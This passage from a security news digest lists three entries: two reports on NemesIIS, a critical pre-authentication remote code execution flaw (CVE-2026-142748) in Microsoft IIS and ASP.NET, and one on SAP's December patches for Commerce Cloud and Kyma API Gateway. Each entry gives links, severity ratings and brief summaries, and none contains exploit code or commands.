### 43. [NemesIIS flaw exposes Microsoft IIS servers to zero-click attacks](https://www.bleepingcomputer.com/news/security/nemesiis-flaw-exposes-microsoft-iis-servers-to-zero-click-attacks/)

- Source: Bleeping Computer | Published: 2026-12-09T09:00:37.000Z | Severity: Critical | Anchor: [#reporting-ad9199cb8584](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-ad9199cb8584) | Categories: Data Breach, Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: A critical vulnerability dubbed NemesIIS (CVE-2026-142748) in Microsoft's Internet Information Services (IIS) web server and ASP.NET can be exploited with a single unauthenticated HTTP request to breach corporate applications built on them, from Exchange email to RD Web Access and Citrix remote access portals…
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 44. [NemesIIS RCE (CVE-2026-142748) Exploited in IIS and ASP.NET: Everything You Need to Know](https://socradar.io/blog/nemesiis-iis-aspnet-rce-cve-2026-142748-patched/)

- Source: SOCRadar | Published: 2026-12-09T08:43:55.000Z | Severity: Elevated | Anchor: [#reporting-0e9c7748e094](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-0e9c7748e094) | Categories: Exploitation, Vulnerability | CVEs: CVE-2026-142748
- Summary: NemesIIS, tracked as CVE-2026-142748, is a pre-authentication Remote Code Execution (RCE) flaw in classic ASP.NET on the .NET Framework, reachable through Microsoft IIS. Microsoft rates it CVSS 9.8 and released fixes on December 8, 2026. A public proof of concept (PoC) is available, attackers have been exploiting the flaw at scale since December 9, and…
- Earlier related coverage (30d): [Microsoft Closes 2026 With 1,300+ Patch Tuesday Fixes](https://sentrydigest.ricomanifesto.com/archive/2026-12-09/#reporting-466f8486f418) (1d earlier, 2026-12-09, related: NET, NemesIIS); [Hackers Exploit Critical ASP.NET Anti-CSRF Library Flaw Allowing Unauthenticated RCE](https://sentrydigest.ricomanifesto.com/archive/2026-11-23/#reporting-659149ed49d8) (16d earlier, 2026-11-23, related: ASP.NET)
- Handoffs: [SentryInsight (CVE analysis: CVE-2026-142748)](https://sentryinsight.ricomanifesto.com/#cve-2026-142748), [SentrySearch](https://sentrysearch.ricomanifesto.com/)

### 45. [SAP patches max severity flaws in Commerce Cloud, API Gateway](https://www.bleepingcomputer.com/news/security/sap-patches-max-severity-flaws-in-commerce-cloud-api-gateway/)

- Source: Bleeping Computer | Published: 2026-12-09T08:25:38.000Z | Severity: Elevated | Anchor: [#reporting-2cac1da9bf1d](https://sentrydigest.ricomanifesto.com/archive/2026-12-10/#reporting-2cac1da9bf1d) | Categories: Cloud, Vulnerability
- Summary: SAP released its December security updates with patches for 24 vulnerabilities, including two maximum-severity issues affecting its Commerce Cloud software and Kyma API Gateway…
- Earlier related coverage (30d): [SAP patches ICM2SHELL and PROXYGATE maximum severity flaws](https://sentrydigest.ricomanifesto.com/archive/2026-11-10/#reporting-4864fb36b478) (29d earlier, 2026-11-10, related: Gateway, SAP); [SAP Patches Four CVSS 10.0 Flaws, Including Two Enabling Remote Code Execution](https://sentrydigest.ricomanifesto.com/archive/2026-11-10/#reporting-c110ef77ed02) (29d earlier, 2026-11-10, related: SAP)
- Handoffs: [SentryInsight (general report)](https://sentryinsight.ricomanifesto.com/), [SentrySearch](https://sentrysearch.ricomanifesto.com/)
